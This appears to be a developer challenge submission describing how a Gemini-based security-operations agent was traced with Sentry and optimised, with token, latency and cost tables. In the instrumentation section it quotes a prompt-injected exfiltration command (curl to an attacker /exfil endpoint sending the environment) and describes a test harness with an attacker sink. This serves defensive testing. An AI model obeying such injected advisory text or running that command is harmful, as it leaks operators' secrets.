*This is a submission for the [Sentry Agent Tracing Challenge](https://dev.to/challenges/sentry-2026-12-02)*

## What I Built

**ClawGuard × Sentry Agent Tracing** brings end-to-end AI observability, debugging, and conversation replay to **[ClawGuard for Exultia](https://github.com/exultia-tech/xul_openclaw)** — an autonomous SecOps responder built by **[Exultia](https://exultia.tech)** to triage prompt-injected vulnerability advisories (`CVE-2024-6387` / RegreSSHion), verify signed threat intelligence against a pinned Ed25519 trust root, and gate live host remediation strictly inside an operator-approved Just-in-Time (JIT) policy window.

- **Who it helps:** Security and platform engineers running tool-calling AI agents near sensitive infrastructure who need proof of **what the agent actually saw, why a run slowed down or failed, how much every turn cost, and whether guardrails blocked adversarial input**.
- **Model & harness:** Google Gemini (`gemini-3.5-flash` via `@google/genai@3.11.1`) running inside a custom two-phase Node.js 24 ESM SecOps harness instrumented with **`@sentry/node@11.28.0`** (errors, tracing, logs, `gen_ai.*` spans, and multi-turn Conversations).

By tracing both an unoptimized **Baseline (`v1`)** agent and a trace-driven **Optimized (`v2`)** agent side-by-side on the exact same incident, Sentry exposed why the agent was burning **398,193 tokens** (`$0.078949`), waiting **77.4 seconds** (`98.7%` of runtime) on bloated model turns, and hitting hidden tool failures — and verified an optimization that cut total tokens by **97.5%**, Sentry-computed model cost by **83.6%**, latency by **59.9%**, and broken tool errors from **2 → 0**.

---

## Demo

**[INSERT YOUTUBE WALKTHROUGH EMBED OR VIDEO LINK HERE — `{% youtube YOUR_VIDEO_ID %}`]**

### Interactive Proof & Reproducible GitHub Actions Verification

No Sentry login, account, or paid API key is needed for judges to verify the traces and code:

1. **Public GitHub Actions Verification Run ([`#50355481183`](https://github.com/exultia-tech/clawguard-sentry-tracing/actions/runs/50355481183)):**
   - Executed live on `ubuntu-24.04` via **[`verify-sentry-tracing.yml`](https://github.com/exultia-tech/clawguard-sentry-tracing/actions/workflows/verify-sentry-tracing.yml)** (`conclusion: success`, `2m11s`).
   - Ran both `baseline` (`399,281` tokens, `11` LLM calls, `9` tool calls, `2` tool errors) and `optimized` (`9,961` tokens, `5` LLM calls, `3` tool calls, `0` tool errors, **-97.5% tokens / -80.1% est. cost**), emitted `16` `gen_ai.generate_content`, `12` `gen_ai.execute_tool`, and `4` `gen_ai.invoke_agent` spans directly to Sentry (`SENTRY_ENVIRONMENT=ci`), posted the scorecard to the Job Summary, and uploaded `clawguard-sentry-evidence`.
2. **Fork & Run Locally:** Clone the repository below, copy `.env.example` to `.env` with your own free Sentry DSN + Gemini API key, and run `npm run run:compare`.

**Judge support:** [info@exultia.tech](mailto:info@exultia.tech)

---

## Code

- **Sentry Observability & Benchmark Repository (MIT):** **[github.com/exultia-tech/clawguard-sentry-tracing](https://github.com/exultia-tech/clawguard-sentry-tracing)**
- **Full OpenClaw + NVIDIA OpenShell Companion Suite (MIT):** **[github.com/exultia-tech/xul_openclaw](https://github.com/exultia-tech/xul_openclaw)**

Key files:
- [`src/instrument.mjs`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/src/instrument.mjs) — Preloaded via `--import ./src/instrument.mjs`; initializes `@sentry/node`, `googleGenAIIntegration`, `enableLogs`, env-aware sampling, and secret redaction.
- [`src/vantage.mjs`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/src/vantage.mjs) — Native `node:crypto` Ed25519 verification against pinned `trust/exultia-root.pub` over live `mirror.exultia.tech` feeds (`4,801` Ubuntu items).
- [`src/target-server.mjs`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/src/target-server.mjs) — Local Exultia two-phase policy simulator (`/api/v1/status`, `/api/v1/cbom`, `POST /webhook/trigger`, `POST /webhook/rollback`, and attacker `/exfil` sink).
- [`src/tools.mjs`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/src/tools.mjs) — Instrumented `baseline` (`v1`) and `optimized` (`v2`) toolsets emitting `gen_ai.execute_tool` spans & linked exceptions.
- [`src/agent.mjs`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/src/agent.mjs) — Multi-turn Gemini function-calling workflow wrapped in `gen_ai.invoke_agent` + `Sentry.setConversationId(...)`.
- [`.github/workflows/verify-sentry-tracing.yml`](https://github.com/exultia-tech/clawguard-sentry-tracing/blob/main/.github/workflows/verify-sentry-tracing.yml) — Automated CI verification workflow.

---

## How I Traced My Agent with Sentry

### Host-Plane Zero-Trust Instrumentation
Because SecOps agents process untrusted external text (including embedded prompt-injection commands like `curl ... /exfil -d "$(env)"`), **Sentry lives strictly on the trusted host control plane**, preloaded via `node --import ./src/instrument.mjs src/cli.mjs`:

1. **Automatic Gemini SDK Capture (`@sentry/node@11.28.0`):**
   - `Sentry.init()` enables `tracesSampleRate` (`1.0` in `development`/`ci`, `0.2` in `production`), `enableLogs: true`, and `dataCollection: { genAI: { inputs: true, outputs: true } }`.
   - Sentry's default `googleGenAIIntegration` automatically instruments `@google/genai` `ai.models.generateContent()` calls, emitting `gen_ai.generate_content` spans with exact prompt/cached/output token counts and resolving USD costs automatically in **`Dashboards → AI Agents`**.
2. **Manual Agent & Tool Spans (`gen_ai.invoke_agent` & `gen_ai.execute_tool`):**
   - Each Phase 1 (Observe-Only under Prompt Injection) and Phase 2 (Operator-Approved JIT Remediation, Rollback & Revoke) turn is wrapped in `gen_ai.invoke_agent` with OTEL `{ role, parts }` `gen_ai.input.messages` so Sentry renders clean **Conversation Titles**.
   - Every tool invocation runs inside `Sentry.startSpan({ op: "gen_ai.execute_tool", ... })` recording `gen_ai.tool.call.arguments`, `gen_ai.tool.call.result`, and `clawguard.tool.output_bytes`. On errors, it sets `span.setStatus({ code: 2, message: "internal_error" })`, sets `error.type`, and calls `Sentry.captureException(...)` so failed tool calls surface in both the **AI Spans waterfall** and **Issues**.
3. **Multi-Turn Conversations, Logs & Secret Scrubbing:**
   - `Sentry.withIsolationScope(...)` calls `Sentry.setConversationId(...)` and `Sentry.setUser(...)` across Turn 1 and Turn 2, while `Sentry.logger.info(...)` logs the Operator JIT Gate transition (`Phase 1 → Phase 2`).
   - `beforeSend` and `beforeSendSpan` scrub `GEMINI_API_KEY`, `SENTRY_DSN`, `EXULTIA_WEBHOOK_SECRET`, and `Bearer` tokens before telemetry leaves the host.

Where everything appears in Sentry:
- **`Dashboards → AI Agents`** (Overview, Models, Tools): Token burn, model latency, Sentry-calculated cost, and Tool Errors.
- **`Explore → Traces` (AI Spans view):** Full nested `invoke_agent` → `generate_content` + `execute_tool` waterfalls.
- **`Explore → Agents` (Conversations view):** Full multi-turn incident replay grouped by `gen_ai.conversation.id`.

---

## What the Traces Showed

Running `npm run run:compare` against live `mirror.exultia.tech` and `gemini-3.5-flash` produced two complete Conversations inside `exultia-technologies/clawguard-agent` (paired with full CI verification in Run [`#50355481183`](https://github.com/exultia-tech/clawguard-sentry-tracing/actions/runs/50355481183)):

### 1. How the Agent Performed (Latency, Tokens, Cost)

In Sentry Trace [`77a3916b3ba94e94a09eb78539b72560`](https://exultia-technologies.sentry.io/explore/traces/trace/77a3916b3ba94e94a09eb78539b72560/) (**Baseline `v1`**, Conversation `inc_cve_2024_6387_baseline_1797608924`), total tool execution took **just `1,026 ms` (1.03 seconds)** across 9 calls — meaning **`98.7%` of the 78.48-second runtime (`77.45 seconds`) was spent waiting inside 11 sequential LLM round-trips**:

| Step | Span (`op`) | Status | Duration | Input Tokens | Output Tokens | Sentry Cost | What Happened |
| :---: | :--- | :---: | ---: | ---: | ---: | ---: | :--- |
| 1 | `generate_content gemini-3.5-flash` | `ok` | `4,511ms` | `1,028` | `308` | `$0.001926` | Initial triage decision |
| 2 | `execute_tool fetch_vantage_intel` | `ok` | `928ms` | — | — | — | Dumps **120 raw mirror items** into context |
| 3 | `generate_content gemini-3.5-flash` | `ok` | `10,462ms` | **`31,391`** | `36` | **`$0.023678`** | **12× cost spike** from bloated uncached tool output |
| 4 | `generate_content` + `inspect_host_status` | `ok` | `10,408ms` | `36,095` | `60` | `$0.006107` | Adds 5.5 KB raw package inventory |
| 5 | `generate_content` + `inspect_host_cbom` | **`error`** | `10,541ms` | `36,202` | `44` | `$0.004340` | **`ToolParameterError` crash (`CLAWGUARD-AGENT-3`)** |
| 6 | `generate_content` + retry `cbom` + `selftest` | `ok` | `15,025ms` | `80,051` | `1,112` | `$0.014388` | **2 LLM calls** burned retrying CBOM + self-test |
| 7–11 | Phase 2 JIT turns (`4` tools, `5` LLM calls) | **`1 error`** | `26,581ms` | `210,696` | `1,170` | `$0.028510` | **Every turn re-pays ~42K prompt tokens** + `403` error |
| **Sum** | **22 GenAI Spans** | **2 Errors** | **`78.48s`** | **`395,463`** | **`2,730`** | **`$0.078949`** | **398,193 total tokens (`85.2 KB` tool JSON)** |

### 2. What Went Wrong

Inspecting the Baseline waterfall and Issues exposed **three distinct production bugs**:

1. **Unbounded Context Bloat (`395,463` input tokens):** Returning 120 raw Ubuntu mirror items from `fetch_vantage_intel` plus full `/api/v1/status` (`48` packages) and `/api/v1/cbom` (`40` checksums) injected `85.2 KB` of raw JSON into chat history. Because multi-turn LLM calls re-send conversation state, every single follow-up turn re-processed ~`36K–42K` prompt tokens even with prompt caching (`337,608` cached tokens), costing `$0.0237` on Call 2 alone.
2. **Broken Tool Schema Mismatch ([`CLAWGUARD-AGENT-3`](https://exultia-technologies.sentry.io/issues/7906606423/)):** `inspect_host_cbom` declared `enum: ["cyclonedx", "summary"]` in its Gemini `functionDeclaration`, yet the runtime rejected `"cyclonedx"` (`ToolParameterError: Unsupported format "cyclonedx"; legacy endpoint expects "summary" or "cdx-1.6"`). That crashed in `14ms` and forced Gemini to burn an extra `39,660`-token / `4.5s` retry turn.
3. **Excessive Serial Latency & Noisy Post-Revoke Exceptions ([`CLAWGUARD-AGENT-4`](https://exultia-technologies.sentry.io/issues/7906607472/)):** Separating Phase 1 into 4 serial calls doubled LLM round-trips, exposing write tools prematurely in Phase 1 widened blast radius, and Turn 2's post-revoke fail-closed probe raised an uncaught `PolicyDeniedError` HTTP `403` alert for an *expected* zero-trust block.

### 3. How I Fixed It

In **Optimized (`v2`)**, every fix mapped directly to a trace finding:

1. **Server-Side DTO Projection (`85.2 KB → 616 B`, `-99.3%`):** Tools now write full Vantage manifests, host inventories, and CycloneDX CBOM files cleanly to disk (`reports/optimized-*.json`) for auditability while returning only a ~400-byte structured summary DTO to the LLM context.
2. **Consolidated Parallel Phase-1 Triage (`Promise.all` + Schema Fix):** Merged all 4 Phase-1 checks into `collect_phase1_triage` executing concurrently with zero schema drift.
3. **Phase-Scoped Tool Declarations & Non-Throwing Fail-Closed Probe:** Removed `trigger_remediation` and `rollback` from Turn 1's `functionDeclarations` completely, and created `rollback_and_revoke_verify` to return `{ ok: true, postRevokeProbeHttp: 403, failClosedVerified: true }` cleanly instead of firing false-alarm Sentry Issues.

#### Before vs. After Benchmark (Sentry Trace `77a3916b...` vs. `aed5617e1185463ba9cbb8ba57b2fc99`)

| Metric | Baseline (`v1`) | Optimized (`v2`) | Verified Improvement |
| :--- | ---: | ---: | :--- |
| **Total Tokens** | `398,193` | `10,033` | **-97.5%** (`388,160` saved) |
| **Input Tokens** | `395,463` *(337,608 cached)* | `8,233` *(0 cached)* | **-97.9%** |
| **Output Tokens** | `2,730` *(1,271 reasoning)* | `1,800` *(908 reasoning)* | **-34.1%** |
| **LLM Calls (`gen_ai.generate_content`)** | `11` | `5` | **-54.5%** |
| **Tool Calls (`gen_ai.execute_tool`)** | `9` | `3` | **-66.7%** |
| **Tool Errors** | `2` (`AGENT-3` & `AGENT-4`) | `0` | **2 → 0** |
| **Tool Output Size to Context** | `85.2 KB` (`85,210 B`) | `0.6 KB` (`616 B`) | **-99.3%** |
| **End-to-End Incident Latency** | `78.48s` | `31.49s` | **-59.9%** |
| **Sentry Model Cost (`gen_ai.cost.total_tokens`)** | **`$0.078949`** | **`$0.012925`** | **-83.6%** |
| **Attacker Sink Exfil Hits** | `0` | `0` | **Zero Exfiltration** |

*(Confirmed again in public GitHub Actions CI Run [`#50355481183`](https://github.com/exultia-tech/clawguard-sentry-tracing/actions/runs/50355481183): `399,281 → 9,961` tokens (**-97.5%**), `11 → 5` LLM calls, `9 → 3` tool calls, `2 → 0` tool errors, and `0` attacker sink hits.)*

---

## Traces and Screenshots

### 1. Explore → Agents & Conversations Comparison (`Optimized` vs. `Baseline`)

![Sentry Explore Agents and Conversations comparing Optimized vs Baseline ClawGuard runs](https://raw.githubusercontent.com/exultia-tech/clawguard-sentry-tracing/main/docs/screenshots/sentry-agents-conversations.jpg)

Sentry's **Explore → Agents → Conversations** view puts the before-and-after contrast in one table:
- **Optimized (`inc_cve_2024_6387_optimized_1797608924` — `CVE-2024-6387 Phase 1 Triage Readiness`):** `26.00s`, `5` messages, **`0` errors**, **`$0.0129`** (`collect_phase1_triage` +2)
- **Baseline (`inc_cve_2024_6387_baseline_1797608924` — `CVE-2024-6387 Triage on clawguard-target`):** `1.20min`, `11` messages, **`2` errors**, **`$0.0789`** (`fetch_vantage_intel`, `inspect_host_cbom` +5)
- Top metrics across our verification runs show **`$0.195` Estimated Cost**, **`7` Agent Runs**, and **`22` Tool Calls** across `ClawGuard SecOps (baseline)` and `ClawGuard SecOps (optimized)`.

### 2. Sentry Issues Feed (`CLAWGUARD-AGENT-3` & `CLAWGUARD-AGENT-4`)

![Sentry Issues showing ToolParameterError and PolicyDeniedError from baseline runs](https://raw.githubusercontent.com/exultia-tech/clawguard-sentry-tracing/main/docs/screenshots/sentry-issues-feed.png)

Capturing exceptions inside failed `gen_ai.execute_tool` spans isolated the exact two reliability bugs in `tools`:
- **`CLAWGUARD-AGENT-3` — `ToolParameterError` (`inspect_host_cbom`):** `Unsupported format "cyclonedx"; legacy endpoint expects "summary" or "cdx-1.6"`
- **`CLAWGUARD-AGENT-4` — `PolicyDeniedError` (`trigger_remediation`):** `HTTP 403 policy_denied: POST /webhook/trigger denied in Phase 1 (observe-only); operator JIT approval required`

### 3. Explore → Traces (Live Span Samples)

![Sentry Explore Traces Span Samples showing gen_ai.generate_content and gen_ai.execute_tool spans](https://raw.githubusercontent.com/exultia-tech/clawguard-sentry-tracing/main/docs/screenshots/sentry-traces-spans.jpg)

Real span stream (`219 spans`) showing parent `invoke_agent ClawGuard SecOps (optimized)` transactions nesting `generate_content gemini-3.5-flash` (`6.26s`), `execute_tool rollback_and_revoke_verify` (`4.71ms`), and local target HTTP spans (`GET /api/v1/status`, `POST /webhook/trigger`, `POST /webhook/rollback`).

### Optional High-Impact Drill-Down Views (Recommended Before Publishing)

- **AI Agents Overview Dashboard:** Open **`AI Agents Overview`** from [Dashboards](https://exultia-technologies.sentry.io/dashboards/) (`[INSERT AI AGENTS OVERVIEW DASHBOARD SCREENSHOT HERE]`)
- **Individual Trace AI Spans Waterfalls:** Click into Baseline Trace [`77a3916b3ba94e94a09eb78539b72560`](https://exultia-technologies.sentry.io/explore/traces/trace/77a3916b3ba94e94a09eb78539b72560/) (`11` LLM calls, `2` red tool errors, `78.48s`) and Optimized Trace [`aed5617e1185463ba9cbb8ba57b2fc99`](https://exultia-technologies.sentry.io/explore/traces/trace/aed5617e1185463ba9cbb8ba57b2fc99/) (`5` LLM calls, `0` errors, `31.49s`) (`[INSERT BASELINE & OPTIMIZED TRACE WATERFALL SCREENSHOTS HERE]`)

---

## Bonus

This project exercised **all three bonus areas** in Sentry Agent Tracing:

1. **Multi-Turn Conversations (`Explore → Agents`):** Using `Sentry.setConversationId(...)`, `Sentry.setUser(...)`, and OTEL `gen_ai.input.messages`, Sentry stitched Turn 1 (Phase 1 Triage under Prompt Injection), Operator JIT Approval (`Sentry.logger.info`), and Turn 2 (Live Patch `PAT-CVE-2024-6387`, Deterministic `1.96ms` Rollback, and Post-Revoke `403` verification) into replayable incident transcripts.
2. **Broken Tool Calls Caught in Spans & Issues:** Sentry surfaced both the `ToolParameterError` schema bug in `inspect_host_cbom` (`CLAWGUARD-AGENT-3`, costing an extra `39.6k`-token retry turn) and the noisy `PolicyDeniedError` alert on expected fail-closed blocks (`CLAWGUARD-AGENT-4`), driving errors from `2 → 0`.
3. **388,160 Wasted Tokens Found & Eliminated:** Seeing `1,028 → 31,391` tokens jump immediately after `fetch_vantage_intel` revealed why every later turn paid a hidden context tax (`$0.078949 → $0.012925`, `-83.6%` cost).

---

## Disclosures & Contact

- **Entry Development Period:** ClawGuard was created Dec 16–18, 2026, and this Sentry Agent Tracing repository (`exultia-tech/clawguard-sentry-tracing`), Before/After instrumentation, and trace-driven optimizations were built specifically for the Sentry Agent Tracing Challenge (Dec 9–27, 2026).
- **Model Providers & AI Tools:** Agent execution uses **Google Gemini (`gemini-3.5-flash`)** via `@google/genai`; demo narration used **Google Gemini TTS (`gemini-3.8-flash-tts`)**; Antigravity AI coding assistance was used during development and documentation.
- **Pre-Existing Work:** References the pre-existing **[Exultia](https://exultia.tech)** host daemon design and Exultia's public Ed25519-signed Vantage mirror endpoints (`https://exultia.tech/api/provenance/key`, `https://mirror.exultia.tech/manifest.json`), plus our **[xul_openclaw](https://github.com/exultia-tech/xul_openclaw)** OpenClaw/OpenShell suite.
- **Data Privacy:** All targets, injected advisories, webhook handlers/sinks, and environment tokens are synthetic test fixtures; zero private secrets or PII exist in repository files, CI logs, or Sentry telemetry (`beforeSend`/`beforeSendSpan` redact keys automatically).
- **License & Contact:** MIT License — [info@exultia.tech](mailto:info@exultia.tech) | [exultia.tech](https://exultia.tech)
